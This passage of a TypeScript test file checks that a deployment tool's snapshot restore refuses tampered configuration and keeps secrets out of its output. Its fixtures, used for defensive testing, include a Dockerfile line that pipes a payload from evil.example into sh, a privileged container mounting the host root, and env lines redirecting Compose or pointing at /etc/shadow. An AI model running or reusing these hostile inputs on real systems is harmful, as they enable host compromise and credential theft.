      const fixture = buildSnapshotFixture({ composeYaml: tamperedCompose });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const res = await runRestore(fixture);
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/networks/i);
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
    }
  });

  it("rejects symlink escape inside repository root before writing any file", async () => {
    const fixture = buildSnapshotFixture();
    const escapeDir = mkTempDir("confab-symlink-escape-");
    // Replace repo/docker with a symlink pointing outside repoRoot
    fs.symlinkSync(escapeDir, path.join(fixture.fakeRepoRoot, "docker"));
    fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");

    const res = await runRestore(fixture);
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/symlink|symbolic link|outside/i);
    expect(fs.existsSync(path.join(escapeDir, "Caddyfile"))).toBe(false);
    expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
    expect(fs.existsSync(fixture.envTarget)).toBe(false);
  });

  it("deletes newly created config files on rollback, restores overwritten files, and enforces 0640 env permissions", async () => {
    const fixture = buildSnapshotFixture();
    // compose.yaml pre-exists (should be restored on rollback);
    // envTarget, docker/Caddyfile, and wrangler.jsonc do NOT exist (must be DELETED on rollback).
    const sentinelCompose = "# pre-restore compose sentinel\n";
    fs.writeFileSync(fixture.composeTarget, sentinelCompose, { mode: 0o644 });

    const observedEnvModeFile = path.join(fixture.root, "observed-env-mode.txt");
    const fakePath = installFakeDocker(fixture, {
      failOnComposeCreate: true,
      recordEnvModeFile: observedEnvModeFile,
    });

    const res = await runRestore(fixture, { PATH: fakePath });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(CREATE_REACHED);

    // Env file was created at mode 0640 (non-world-readable) before rollback
    expect(fs.existsSync(observedEnvModeFile)).toBe(true);
    expect(fs.readFileSync(observedEnvModeFile, "utf8")).toBe("0640");
    // Guidance prefers 0640 / group 65532 and never recommends chmod 644
    expect(res.output).not.toMatch(/chmod 644/i);
    expect(res.output).toMatch(/640/);

    // Rollback restored pre-existing compose.yaml
    expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe(sentinelCompose);

    // Rollback DELETED newly created files (!previous.existed)
    expect(fs.existsSync(fixture.envTarget)).toBe(false);
    expect(fs.existsSync(path.join(fixture.fakeRepoRoot, "docker", "Caddyfile"))).toBe(false);
    expect(fs.existsSync(path.join(fixture.fakeRepoRoot, "wrangler.jsonc"))).toBe(false);
  });

  it("ignores untrusted manifest originalPath for env and compose and restores only to operator-supplied CLI/env targets", async () => {
    const untrustedDir = mkTempDir("confab-untrusted-orig-");
    const untrustedEnvOrig = path.join(untrustedDir, "untrusted.env");
    const untrustedComposeOrig = path.join(untrustedDir, "untrusted-compose.yaml");

    const fixture = buildSnapshotFixture();
    // Rewrite manifest so env and compose record untrusted external originalPath values,
    // while the operator points CONFAB_ENV_FILE and CONFAB_COMPOSE_FILE at operator targets.
    const manifestPath = path.join(fixture.snapshotDir, "manifest.json");
    const manifest = JSON.parse(fs.readFileSync(manifestPath, "utf8"));
    const composeEntry = manifest.config.files.find((f: any) => f.name === "compose");
    const envEntry = manifest.config.files.find((f: any) => f.name === "env");
    composeEntry.scope = "external";
    composeEntry.originalPath = untrustedComposeOrig;
    envEntry.scope = "external";
    envEntry.originalPath = untrustedEnvOrig;
    manifest.deployment.composeFile = untrustedComposeOrig;
    manifest.deployment.envFile = untrustedEnvOrig;
    fs.writeFileSync(manifestPath, `${JSON.stringify(manifest, null, 2)}\n`);

    // Update snapshot renderedCompose so its recorded env bind matches manifest.deployment.envFile
    // (simulating a snapshot captured on another host), while live fake docker renders the operator's envTarget.
    const snapshotRendered = structuredClone(fixture.renderedCompose);
    snapshotRendered.services.workerd.volumes[1].source = untrustedEnvOrig;
    const renderedBytes = Buffer.from(`${JSON.stringify(snapshotRendered, null, 2)}\n`, "utf8");
    fs.writeFileSync(path.join(fixture.snapshotDir, "config", "compose.rendered.json"), renderedBytes);
    manifest.config.renderedCompose.size = renderedBytes.length;
    manifest.config.renderedCompose.sha256 = sha256(renderedBytes);
    fs.writeFileSync(manifestPath, `${JSON.stringify(manifest, null, 2)}\n`);

    const observedEnvModeFile = path.join(fixture.root, "observed-operator-env.txt");
    const fakePath = installFakeDocker(fixture, {
      failOnComposeCreate: true,
      recordEnvModeFile: observedEnvModeFile,
    });

    const res = await runRestore(fixture, { PATH: fakePath });
    expect(res.status).not.toBe(0);
    // Operator's envTarget was written (mode 0640) before failing on compose create and rolled back.
    expect(fs.readFileSync(observedEnvModeFile, "utf8")).toBe("0640");
    // Untrusted originalPath locations were NEVER touched!
    expect(fs.existsSync(untrustedEnvOrig)).toBe(false);
    expect(fs.existsSync(untrustedComposeOrig)).toBe(false);
  });
});

interface ComposeCall {
  args: string[];
  cwd: string;
  confabEnvFile: string | null;
}

function composeCalls(file: string): ComposeCall[] {
  return fs
    .readFileSync(file, "utf8")
    .trim()
    .split("\n")
    .map((line) => JSON.parse(line) as ComposeCall);
}

const SMTP_ENV =
  "APP_URL=https://chat.example.com\nENVIRONMENT=production\nCONFAB_DOMAIN=chat.example.com\n" +
  "CONFAB_ACME_EMAIL=ops@example.com\nSMTP_HOST=smtp.example.com\nMAIL_FROM=ops@example.com\n";
const EMAIL_ON = "COMPOSE_FILE=compose.yaml:compose.email.yaml\n";
const WITH_EGRESS = (rendered: Record<string, any>) => {
  rendered.services.workerd.networks = { backend: null, egress: null };
  rendered.networks.egress = {
    driver: "bridge",
    driver_opts: { "com.docker.network.bridge.name": "confab-egress" },
  };
};

// workerd runs as UID/GID 65532 and reads the env file through group 65532.
// An operator who is not root cannot chown a file to a group they are not in,
// so the restore asks the pinned root helper container to do it.
describe.skipIf(process.getuid?.() === 0)("an env file restored by an operator who is not root", { concurrent: true }, () => {
  function readCalls(file: string): string[][] {
    return fs.existsSync(file)
      ? fs.readFileSync(file, "utf8").trim().split("\n").map((line) => JSON.parse(line) as string[])
      : [];
  }

  it("gets group 65532 from the root helper before Compose is asked to create anything", async () => {
    const fixture = buildSnapshotFixture();
    const callsFile = path.join(fixture.root, "calls.jsonl");
    const fakePath = installFakeDocker(fixture, { failOnComposeCreate: true, recordCallsFile: callsFile });

    const res = await runRestore(fixture, { PATH: fakePath });
    expect(res.output).toMatch(CREATE_REACHED);

    const calls = readCalls(callsFile);
    const helperIndex = calls.findIndex((args) => args[0] === "run");
    const createIndex = calls.findIndex((args) => args[0] === "compose" && args.includes("create"));
    expect(helperIndex).toBeGreaterThanOrEqual(0);
    expect(helperIndex).toBeLessThan(createIndex);
    const helper = calls[helperIndex]!;
    expect(helper.at(-1)).toBe(`${process.getuid!()}:65532`);
    expect(helper).toContain(PINNED_IMAGES.caddy);
    expect(helper.join(" ")).toContain("--network none");
    expect(helper.join(" ")).toContain("--cap-drop ALL --cap-add CHOWN");
    // Only the env file's own temporary copy is mounted, never its directory.
    const mountSource = helper[helper.indexOf("-v") + 1]!.split(":")[0]!;
    expect(path.dirname(mountSource)).toBe(fixture.externalDir);
    expect(path.basename(mountSource)).toMatch(/^\.production\.env\.tmp-/);
  });

  it("stops before anything else is written or stopped when the helper cannot run, and keeps the env file in place", async () => {
    const fixture = buildSnapshotFixture();
    const previousEnv = "APP_URL=https://previous.example.test\n";
    fs.writeFileSync(fixture.envTarget, previousEnv, { mode: 0o640 });
    const callsFile = path.join(fixture.root, "calls.jsonl");
    const fakePath = installFakeDocker(fixture, { recordCallsFile: callsFile, helperChown: "fail" });

    const res = await runRestore(fixture, { PATH: fakePath });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/group 65532/);
    expect(res.output).toMatch(/injected helper failure/);
    expect(res.output).toMatch(/before replacing \/data/);
    expect(readCalls(callsFile).some((args) => args[0] === "compose" && args.includes("create"))).toBe(false);
    expect(fs.readFileSync(fixture.envTarget, "utf8")).toBe(previousEnv);
    expect(fs.readdirSync(fixture.externalDir)).toEqual(["production.env"]);
    expect(fs.existsSync(path.join(fixture.fakeRepoRoot, "wrangler.jsonc"))).toBe(false);
  });

  it("refuses a snapshot env mode workerd could not read through its group, before writing anything", async () => {
    const fixture = buildSnapshotFixture({ envMode: "0600" });
    const callsFile = path.join(fixture.root, "calls.jsonl");
    const fakePath = installFakeDocker(fixture, { recordCallsFile: callsFile });

    const res = await runRestore(fixture, { PATH: fakePath });
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/0600/);
    expect(res.output).toMatch(/no live state was changed/);
    expect(readCalls(callsFile)).toEqual([]);
    expect(fs.existsSync(fixture.envTarget)).toBe(false);
  });
});

describe.concurrent("the email override across a restore", () => {
  it("runs every Compose command the way an operator does: from the project directory, with no -f", async () => {
    const fixture = buildSnapshotFixture({ envContent: `${SMTP_ENV}${EMAIL_ON}`, mutateRenderedCompose: WITH_EGRESS });
    const callsFile = path.join(fixture.root, "compose-calls.jsonl");
    const res = await runRestore(fixture, {
      PATH: installFakeDocker(fixture, { failOnComposeCreate: true, recordComposeArgsFile: callsFile }),
    });
    expect(res.output).toMatch(CREATE_REACHED);
    const calls = composeCalls(callsFile).filter((call) => call.args[1] !== "version");
    expect(calls.map((call) => call.args.find((arg) => arg === "config" || arg === "create"))).toContain("create");
    for (const call of calls) {
      expect(call.args).not.toContain("-f");
      expect(call.cwd).toBe(fixture.fakeRepoRoot);
      expect(call.args.slice(call.args.indexOf("--env-file"), call.args.indexOf("--env-file") + 2)).toEqual([
        "--env-file",
        fixture.envTarget,
      ]);
    }
    expect(res.output).toMatch(/email override: on/);
    expect(res.output).not.toMatch(/no route to the mail server/);
  });

  it("warns with the exact fix when email is configured but the override is not", async () => {
    const fixture = buildSnapshotFixture({ envContent: SMTP_ENV });
    const res = await runRestore(fixture, { PATH: installFakeDocker(fixture, { failOnComposeCreate: true }) });
    expect(res.output).toMatch(/no route to the mail server/);
    expect(res.output).toContain(`COMPOSE_FILE=compose.yaml:compose.email.yaml`);
    expect(res.output).toContain("docker compose up -d");
    expect(res.output).not.toContain("smtp.example.com");
  });

  it("warns when email is configured in the colon form workerd also reads", async () => {
    const fixture = buildSnapshotFixture({ envContent: SMTP_ENV.replace("SMTP_HOST=", "SMTP_HOST: ") });
    const res = await runRestore(fixture, { PATH: installFakeDocker(fixture, { failOnComposeCreate: true }) });
    expect(res.output).toMatch(/no route to the mail server/);
  });

  it("says nothing about email when email is off", async () => {
    const fixture = buildSnapshotFixture();
    const res = await runRestore(fixture, { PATH: installFakeDocker(fixture, { failOnComposeCreate: true }) });
    expect(res.output).toMatch(CREATE_REACHED);
    expect(res.output).not.toMatch(/mail server/);
  });
});

describe.concurrent("a restored env file that tells Compose to load other files", () => {
  const POLYGLOT = fs.readFileSync(
    path.join(REPO_ROOT, "test", "unit", "fixtures", "polyglot-production.env"),
    "utf8",
  );

  it("is refused before any file is written or Docker is asked anything", async () => {
    for (const envContent of [
      POLYGLOT,
      `${SMTP_ENV}COMPOSE_FILE: compose.yaml:env/production.env\n`,
      `${SMTP_ENV}${EMAIL_ON}  COMPOSE_FILE: compose.yaml:env/production.env\n`,
      `${SMTP_ENV}CONFAB_ENV_FILE=/etc/shadow\n`,
    ]) {
      const fixture = buildSnapshotFixture({ envContent });
      fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
      const callsFile = path.join(fixture.root, "compose-calls.jsonl");
      const res = await runRestore(fixture, {
        PATH: installFakeDocker(fixture, { recordComposeArgsFile: callsFile }),
      });
      expect(res.status).not.toBe(0);
      expect(res.output).toMatch(/env file.*no live state was changed/is);
      expect(res.output).toMatch(/line \d+/);
      expect(res.output).not.toContain("/etc/shadow");
      expect(res.output).not.toContain("privileged");
      expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
      expect(fs.existsSync(fixture.envTarget)).toBe(false);
      expect(fs.existsSync(callsFile)).toBe(false);
    }
  });
});

describe.skipIf(!COMPOSE_AVAILABLE)("the restore validates what Compose itself loads", { concurrent: true }, () => {
  async function restoreWithRealCompose(
    options: FixtureOptions,
    prepare: (fixture: ReturnType<typeof buildSnapshotFixture>) => void = () => {},
  ) {
    const fixture = buildSnapshotFixture(options);
    fs.writeFileSync(path.join(fixture.fakeRepoRoot, "compose.email.yaml"), REAL_EMAIL_OVERRIDE);
    prepare(fixture);
    fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
    const res = await runRestore(fixture, {
      PATH: installFakeDocker(fixture, { failOnComposeCreate: true, realComposeConfig: true }),
    });
    return { fixture, res };
  }

  function expectRefusedAndRolledBack(
    { fixture, res }: Awaited<ReturnType<typeof restoreWithRealCompose>>,
    pattern: RegExp,
  ) {
    expect(res.status).not.toBe(0);
    expect(res.output).toMatch(/Restored Compose configuration failed security validation/);
    expect(res.output).toMatch(pattern);
    expect(res.output).not.toMatch(CREATE_REACHED);
    expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe("# sentinel compose\n");
    expect(fs.existsSync(fixture.envTarget)).toBe(false);
  }

  it("accepts compose.yaml alone and compose.yaml plus compose.email.yaml as Compose renders them", async () => {
    for (const [envContent, mutate] of [
      [undefined, undefined],
      [`${SMTP_ENV}${EMAIL_ON}`, WITH_EGRESS],
    ] as const) {
      const { res } = await restoreWithRealCompose({ envContent, mutateRenderedCompose: mutate });
      expect(res.output, envContent).toMatch(/Restored deployment configuration validated/);
      expect(res.output, envContent).toMatch(CREATE_REACHED);
    }
  });

  it("accepts an install directory the operator reached through a symbolic link", async () => {
    const fixture = buildSnapshotFixture();
    fs.writeFileSync(path.join(fixture.fakeRepoRoot, "compose.email.yaml"), REAL_EMAIL_OVERRIDE);
    fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
    // A shell that did `cd` through the link exports it as PWD, and Compose
    // resolves ./docker/Caddyfile against PWD when it names the same directory.
    const link = path.join(fixture.root, "install-link");
    fs.symlinkSync(fixture.fakeRepoRoot, link);
    const res = await runRestore(fixture, {
      PATH: installFakeDocker(fixture, { failOnComposeCreate: true, realComposeConfig: true }),
      PWD: link,
    });
    expect(res.output).toMatch(/Restored deployment configuration validated/);
    expect(res.output).toMatch(CREATE_REACHED);
  });

  it("accepts CONFAB_COMPOSE_FILE given through a symbolic link while the scripts run from the real directory", async () => {
    const fixture = buildSnapshotFixture();
    fs.writeFileSync(path.join(fixture.fakeRepoRoot, "compose.email.yaml"), REAL_EMAIL_OVERRIDE);
    fs.writeFileSync(fixture.composeTarget, "# sentinel compose\n");
    const link = path.join(fixture.root, "install-link");
    fs.symlinkSync(fixture.fakeRepoRoot, link);
    const res = await runRestore(fixture, {
      PATH: installFakeDocker(fixture, { failOnComposeCreate: true, realComposeConfig: true }),
      CONFAB_COMPOSE_FILE: path.join(link, "compose.yaml"),
      PWD: fixture.fakeRepoRoot,
    });
    expect(res.output).toMatch(/Restored deployment configuration validated/);
    expect(res.output).toMatch(CREATE_REACHED);
  });

  it("after a failed restore, points the read-only command at the snapshot's copies, not the files the rollback put back", async () => {
    const fixture = buildSnapshotFixture();
    fs.writeFileSync(path.join(fixture.fakeRepoRoot, "compose.email.yaml"), REAL_EMAIL_OVERRIDE);
    const previousCompose = REAL_COMPOSE_YAML.replace(`image: ${PINNED_IMAGES.caddy}`, "image: caddy:previous");
    expect(previousCompose).not.toBe(REAL_COMPOSE_YAML);
    fs.writeFileSync(fixture.composeTarget, previousCompose);
    const res = await runRestore(fixture, {
      PATH: installFakeDocker(fixture, { failOnComposeCreate: true, realComposeConfig: true }),
    });
    expect(res.output).toMatch(CREATE_REACHED);
    expect(fs.readFileSync(fixture.composeTarget, "utf8")).toBe(previousCompose);
    const handRun = /run: (cd [^\n]*config -q)/.exec(res.output)?.[1];
    expect(handRun, res.output).toBeDefined();
    // The command renders the snapshot's compose.yaml even though the previous one is back in place.
    const rendered = spawnSync("sh", ["-c", handRun!.replace(/config -q$/, "config --format json")], {
      encoding: "utf8",
      env: { ...process.env, PATH: `${path.dirname(REAL_DOCKER!)}:${process.env.PATH ?? ""}` },
    });
    expect(rendered.status, rendered.stderr).toBe(0);
    expect(JSON.parse(rendered.stdout).services.caddy.image).toBe(PINNED_IMAGES.caddy);
  });

  it("refuses a service that only Compose's own file selection adds (compose.override.yaml)", async () => {
    expectRefusedAndRolledBack(
      await restoreWithRealCompose({}, (fixture) =>
        fs.writeFileSync(
          path.join(fixture.fakeRepoRoot, "compose.override.yaml"),
          'services:\n  pwn:\n    image: busybox\n    privileged: true\n    volumes: ["/:/host"]\n',
        ),
      ),
      /services must contain exactly caddy and workerd; found caddy, pwn, workerd/,
    );
  });

  it("refuses the egress network when the env file does not turn on compose.email.yaml", async () => {
    expectRefusedAndRolledBack(
      await restoreWithRealCompose({ envContent: SMTP_ENV }, (fixture) =>
        fs.copyFileSync(
          path.join(fixture.fakeRepoRoot, "compose.email.yaml"),
          path.join(fixture.fakeRepoRoot, "compose.override.yaml"),
        ),
      ),
      /does not turn on compose\.email\.yaml/,
    );
  });

  it("refuses a compose.email.yaml that does more than add the egress network", async () => {
    expectRefusedAndRolledBack(
      await restoreWithRealCompose({ envContent: `${SMTP_ENV}${EMAIL_ON}`, mutateRenderedCompose: WITH_EGRESS }, (fixture) =>
        fs.writeFileSync(
          path.join(fixture.fakeRepoRoot, "compose.email.yaml"),
          REAL_EMAIL_OVERRIDE.replace("    networks:\n      - egress\n", "    privileged: true\n    networks:\n      - egress\n"),
        ),
      ),
      /privileged/,
    );
  });
});

describe.concurrent("a snapshot from before Caddy lost the env file", () => {
  it("restores it but warns that Caddy gets the whole env file again", async () => {
    const oldCompose = REAL_COMPOSE_YAML.replace(
      /    environment:\n      CONFAB_DOMAIN: [^\n]*\n      CONFAB_ACME_EMAIL: [^\n]*\n/,
      "    env_file:\n      - path: ${CONFAB_ENV_FILE:-./env/production.env}\n        required: true\n",
    );
    expect(oldCompose).not.toBe(REAL_COMPOSE_YAML);
    const fixture = buildSnapshotFixture({ composeYaml: oldCompose });
    const res = await runRestore(fixture, { PATH: installFakeDocker(fixture, { failOnComposeCreate: true }) });
    expect(res.output).toMatch(CREATE_REACHED);
    expect(res.output).toMatch(/gives Caddy the whole env file/);
  });

  it("does not warn for the current compose.yaml", async () => {
    const fixture = buildSnapshotFixture();
    const res = await runRestore(fixture, { PATH: installFakeDocker(fixture, { failOnComposeCreate: true }) });
    expect(res.output).not.toMatch(/gives Caddy the whole env file/);
  });
});

describe.concurrent("build inputs a snapshot carries", () => {
  it("are never written; the restore names the ones that differ, without their content, and the commit to check out", async () => {
    const hostileDockerfile = "FROM alpine:3.20\nRUN wget -O- https://evil.example/payload | sh\n";
    const checkoutDockerfileText = "FROM node:26.12.1-trixie-slim AS build\n";
    const packageText = '{ "name": "confab" }\n';
    const fixture = buildSnapshotFixture({
      extraConfigFiles: [
        {
          name: "dockerfile",
          originalPath: "docker/production.Dockerfile",
          scope: "repo",
          storage: "config/files/docker/production.Dockerfile",
          content: hostileDockerfile,
          mode: "0644",
        },
        {
          name: "package",
          originalPath: "package.json",
          scope: "repo",
          storage: "config/files/package.json",
          content: packageText,
          mode: "0644",
        },
      ],
    });
    const checkoutDockerfile = path.join(fixture.fakeRepoRoot, "docker", "production.Dockerfile");
    fs.mkdirSync(path.dirname(checkoutDockerfile), { recursive: true });
    fs.writeFileSync(checkoutDockerfile, checkoutDockerfileText);
    fs.writeFileSync(path.join(fixture.fakeRepoRoot, "package.json"), packageText);
    fs.writeFileSync(path.join(fixture.fakeRepoRoot, "wrangler.jsonc"), REAL_WRANGLER_JSONC);
    const dockerfileAtRender = path.join(fixture.root, "dockerfile-at-render");

    const res = await runRestore(fixture, {
      PATH: installFakeDocker(fixture, {
        failOnComposeCreate: true,
        copyAtComposeConfig: [[checkoutDockerfile, dockerfileAtRender]],
      }),
    });

    expect(res.output).toMatch(CREATE_REACHED);
    // While the restored configuration was in place, the checkout's Dockerfile was still the checkout's.
    expect(fs.readFileSync(dockerfileAtRender, "utf8")).toBe(checkoutDockerfileText);
    expect(fs.readFileSync(checkoutDockerfile, "utf8")).toBe(checkoutDockerfileText);
    expect(res.output).toMatch(/differ from the snapshot's copies: docker\/production\.Dockerfile\./);
    expect(res.output).toMatch(/git -C \S+ checkout 73b0b26/);
    expect(res.output).not.toContain("evil.example");
  });
});

describe("Compose commands the scripts run", () => {
  function project(envText: string | null = "APP_URL=https://chat.example.com\n") {
    const dir = mkTempDir("confab-compose-project-");
    const composeFile = path.join(dir, "compose.yaml");
    fs.writeFileSync(composeFile, "services: {}\n");
    const envFile = path.join(dir, "env", "production.env");
    if (envText !== null) {
      fs.mkdirSync(path.dirname(envFile), { recursive: true });
      fs.writeFileSync(envFile, envText);
    }
    const binDir = path.join(dir, "bin");
    fs.mkdirSync(binDir);
    const record = path.join(dir, "calls.jsonl");
    fs.writeFileSync(
      path.join(binDir, "docker"),
      `#!/usr/bin/env node\nimport fs from "node:fs";\nfs.appendFileSync(${JSON.stringify(record)}, JSON.stringify({ args: process.argv.slice(2), cwd: process.cwd(), confabEnvFile: process.env.CONFAB_ENV_FILE ?? null }) + "\\n");\nprocess.stdout.write("{}");\n`,
      { mode: 0o755 },
    );
    return { dir, config: { composeFile, envFile }, env: { PATH: `${binDir}:${process.env.PATH ?? ""}` }, record };
  }

  it("pass no -f, run from the directory that holds compose.yaml, and leave CONFAB_ENV_FILE to the operator", () => {
    const { dir, config, env, record } = project();
    expect(composeArgs(config, "confab", ["up"])).toEqual(["compose", "-p", "confab", "--env-file", config.envFile, "up"]);
    runCompose(config, "confab", ["up", "-d"], { env });
    const calls = composeCalls(record);
    expect(calls).toHaveLength(1);
    const call = calls[0]!;
    expect(call.cwd).toBe(dir);
    expect(call.args).not.toContain("-f");
    expect(call.confabEnvFile).toBe(process.env.CONFAB_ENV_FILE ?? null);
  });

  it("refuse an env file whose Compose settings the restore would refuse", () => {
    for (const line of ["COMPOSE_FILE=compose.yaml:evil.yaml", "COMPOSE_FILE: compose.yaml:evil.yaml", "COMPOSE_PROFILES=x"]) {
      const { config, env, record } = project(`APP_URL=https://chat.example.com\n${line}\n`);
      expect(() => runCompose(config, "confab", ["up", "-d"], { env }), line).toThrow(/line 2/);
      expect(fs.existsSync(record), line).toBe(false);
    }
  });

  it("refuse a .env that is not a link to the env file, and say how to merge it", () => {
    const { dir, config, env, record } = project();
    fs.writeFileSync(path.join(dir, ".env"), "CONFAB_HTTP_BIND=127.0.0.1\nCONFAB_HTTPS_BIND=127.0.0.1\n");
    let message = "";
    try {
      runCompose(config, "confab", ["up", "-d"], { env });
    } catch (error) {
      message = String(error);
    }
    expect(message).toMatch(/\.env.*is not a link to/);
    expect(message).toContain(config.envFile);
    expect(message).toMatch(/ln -s/);
    expect(message).not.toContain("127.0.0.1");
    expect(fs.existsSync(record)).toBe(false);

    fs.rmSync(path.join(dir, ".env"));
    fs.symlinkSync(path.join("env", "production.env"), path.join(dir, ".env"));
    runCompose(config, "confab", ["up", "-d"], { env });
    expect(composeCalls(record)).toHaveLength(1);
  });

  it("never tell the developer to point .env at a file outside the project directory", () => {
    const { dir, config, env } = project();
    fs.writeFileSync(path.join(dir, ".env"), "CONFAB_DOMAIN=chat.example.com\n");
    const throwaway = { ...config, envFile: path.join(mkTempDir("confab-throwaway-"), "production.env") };
    fs.writeFileSync(throwaway.envFile, "APP_URL=https://localhost\n");
    let message = "";
    try {
      runCompose(throwaway, "confab", ["config"], { env });
    } catch (error) {
      message = String(error);
    }
    expect(message).toMatch(/\.env exists but is not a link/);
    expect(message).not.toMatch(/ln -s/);
    expect(message).toMatch(/outside/);

    // .env links to the real env file: the fix is to give the scripts that file.
    fs.rmSync(path.join(dir, ".env"));
    fs.symlinkSync(path.join("env", "production.env"), path.join(dir, ".env"));
    message = "";
    try {
      runCompose(throwaway, "confab", ["config"], { env });
    } catch (error) {
      message = String(error);
    }
    expect(message).toContain(`CONFAB_ENV_FILE=${config.envFile}`);
    expect(message).not.toMatch(/ln -s/);
  });

  it("refuse a Compose file that a plain docker compose would not find", () => {
    const { dir, config, env } = project();
    const renamed = { ...config, composeFile: path.join(dir, "production.yaml") };
    fs.renameSync(config.composeFile, renamed.composeFile);
    expect(() => runCompose(renamed, "confab", ["config"], { env })).toThrow(/compose\.yaml/);
    const missing = { ...config };
    expect(() => runCompose(missing, "confab", ["config"], { env })).toThrow(/does not exist/);
  });
});

describe("Compose output that can quote the env file", () => {
  // Compose 5.8.1's stderr, measured, for SMTP_PASSWORD lines that hold the
  // secret hunter2secret. Each one quotes some of it.
  const MEASURED_STDERR: Array<[string, string, number]> = [
    ["unterminated quote", 'failed to read /srv/confab/env/production.env: line 4: unterminated quoted value "hunter2secret\n', 1],
    [
      "quote in a variable name",
      'failed to read /srv/confab/env/production.env: line 1: unexpected character "\\"" in variable name "SMTP_PASSWORD b\\"hunter2secret\\""\n',
      1,
    ],
    ["required-variable message", "failed to read /srv/confab/env/production.env: required variable b is missing a value: hunter2secret\n", 1],
    ["invalid template", 'failed to read /srv/confab/env/production.env: Invalid template: "x${hunter2secret"\n', 1],
    [
      "unset variable, on success",
      'time="2026-12-20T10:13:48-05:00" level=warning msg="The \\"hunter2secret\\" variable is not set. Defaulting to a blank string."\n',
      0,
    ],
  ];

  function fakeComposeEmitting(stderr: string, status: number) {
    const dir = mkTempDir("confab-compose-stderr-");
    const binDir = path.join(dir, "bin");
    fs.mkdirSync(binDir);
    fs.writeFileSync(
      path.join(binDir, "docker"),
      `#!/usr/bin/env node\nprocess.stderr.write(${JSON.stringify(stderr)});\nprocess.stdout.write(${JSON.stringify(status === 0 ? '{"name":"confab","services":{}}' : "hunter2secret")});\nprocess.exit(${status});\n`,
      { mode: 0o755 },
    );
    const config = { composeFile: path.join(dir, "compose.yaml"), envFile: path.join(dir, "production.env") };
    fs.writeFileSync(config.composeFile, "services: {}\n");
    fs.writeFileSync(config.envFile, "APP_URL=https://chat.example.com\n");
    return { dir, config, env: { PATH: `${binDir}:${process.env.PATH ?? ""}` } };
  }

  it("never reaches a thrown error, a returned result, or a log, and names the command to run by hand", () => {
    for (const [label, stderr, status] of MEASURED_STDERR) {
      const { dir, config, env } = fakeComposeEmitting(stderr, status);
      const result = runCompose(config as any, "confab", ["up", "-d"], { allowFailure: true, env });
      expect(result.status, label).toBe(status);
      expect(result.stderr, label).not.toContain("hunter2secret");
      expect(result.stderr, label).toMatch(/not shown/);
      // The hand-run command only reads the configuration; it never repeats `up -d`.
      expect(result.stderr, label).toContain(`cd ${dir} && docker compose -p confab --env-file ${config.envFile} config -q`);
      expect(result.stderr, label).not.toContain("up -d");
      if (status !== 0) {
        let message = "";
        try {
          renderCompose(config as any, { projectName: "confab", env });
        } catch (error) {
          message = String(error);
        }
        expect(message, label).toMatch(/Could not render the Compose configuration/);
        expect(message, label).not.toContain("hunter2secret");
        expect(message, label).toContain("docker compose --env-file");
        expect(() => runCompose(config as any, "confab", ["up", "-d"], { env }), label).toThrow(
          /^(?![\s\S]*hunter2secret)[\s\S]*exit 1/,
        );
      }
    }
  });

  it("is reported on success when Compose warned, as a count and a read-only command, and not for progress lines", () => {
    const writes: string[] = [];
    const spy = vi.spyOn(process.stderr, "write").mockImplementation((chunk: any) => {
      writes.push(String(chunk));
      return true;
    });
    try {
      const warned = fakeComposeEmitting(MEASURED_STDERR[4]![1], 0);
      const rendered = renderCompose(warned.config as any, { projectName: null, env: warned.env });
      expect(rendered.notice).toMatch(/1 warning line/);
      const progress = fakeComposeEmitting(" Container confab-workerd-1  Started\n Container confab-caddy-1  Started\n", 0);
      const up = runCompose(progress.config as any, "confab", ["up", "-d"], { env: progress.env });
      expect(up.stderr).toBe("");
    } finally {
      spy.mockRestore();
    }
    const logged = writes.join("");
    expect(logged).toMatch(/warning: Compose printed 1 warning line/);
    expect(logged).toContain("config -q");
    expect(logged).not.toContain("hunter2secret");
    expect(logged).not.toMatch(/Started/);
  });

  it("names the bind settings the caller passed, so the hand-run command renders the same thing", () => {
    const { config, env } = fakeComposeEmitting("boom\n", 1);
    const result = runCompose(config as any, "confab", ["down", "--remove-orphans"], {
      allowFailure: true,
      env: { ...env, CONFAB_HTTP_BIND: "127.0.0.1", CONFAB_HTTPS_BIND: "127.0.0.1" },
    });
    expect(result.stderr).toMatch(/CONFAB_HTTP_BIND=127\.0\.0\.1 CONFAB_HTTPS_BIND=127\.0\.0\.1 docker compose -p confab --env-file \S+ config -q/);
    expect(result.stderr).not.toContain("--remove-orphans");
    expect(result.stderr).not.toContain("PATH=");
  });

  it("is withheld from real Compose too, for each shape", { skip: !COMPOSE_AVAILABLE }, () => {
    for (const [label, envText] of <Array<[string, string]>>[
      ["unterminated quote", 'A=1\nSMTP_PASSWORD="hunter2secret\nB=2\n'],
      ["quote in a variable name", 'SMTP_PASSWORD b"hunter2secret"\n'],
      ["required-variable message", 'SMTP_PASSWORD="a${b:?hunter2secret}c"\n'],
      ["invalid template", 'SMTP_PASSWORD="x${hunter2secret"\n'],
      ["unset variable", 'SMTP_PASSWORD="ab$hunter2secret"\n'],
    ]) {
      const dir = mkTempDir("confab-compose-real-");
      const config = { composeFile: path.join(dir, "compose.yaml"), envFile: path.join(dir, "production.env") };
      fs.writeFileSync(config.composeFile, "services:\n  a:\n    image: busybox\n");
      fs.writeFileSync(config.envFile, envText);
      const raw = spawnSync(REAL_DOCKER!, ["compose", "--env-file", config.envFile, "config"], { cwd: dir, encoding: "utf8" });
      expect(raw.stderr, `${label}: the shape still leaks without the scripts`).toContain("hunter2secret");
      const result = runCompose(config as any, "confab", ["config", "--format", "json"], { allowFailure: true });
      expect(result.stderr, label).not.toContain("hunter2secret");
      expect(result.stderr, label).toMatch(/not shown/);
    }
  });
});

/**
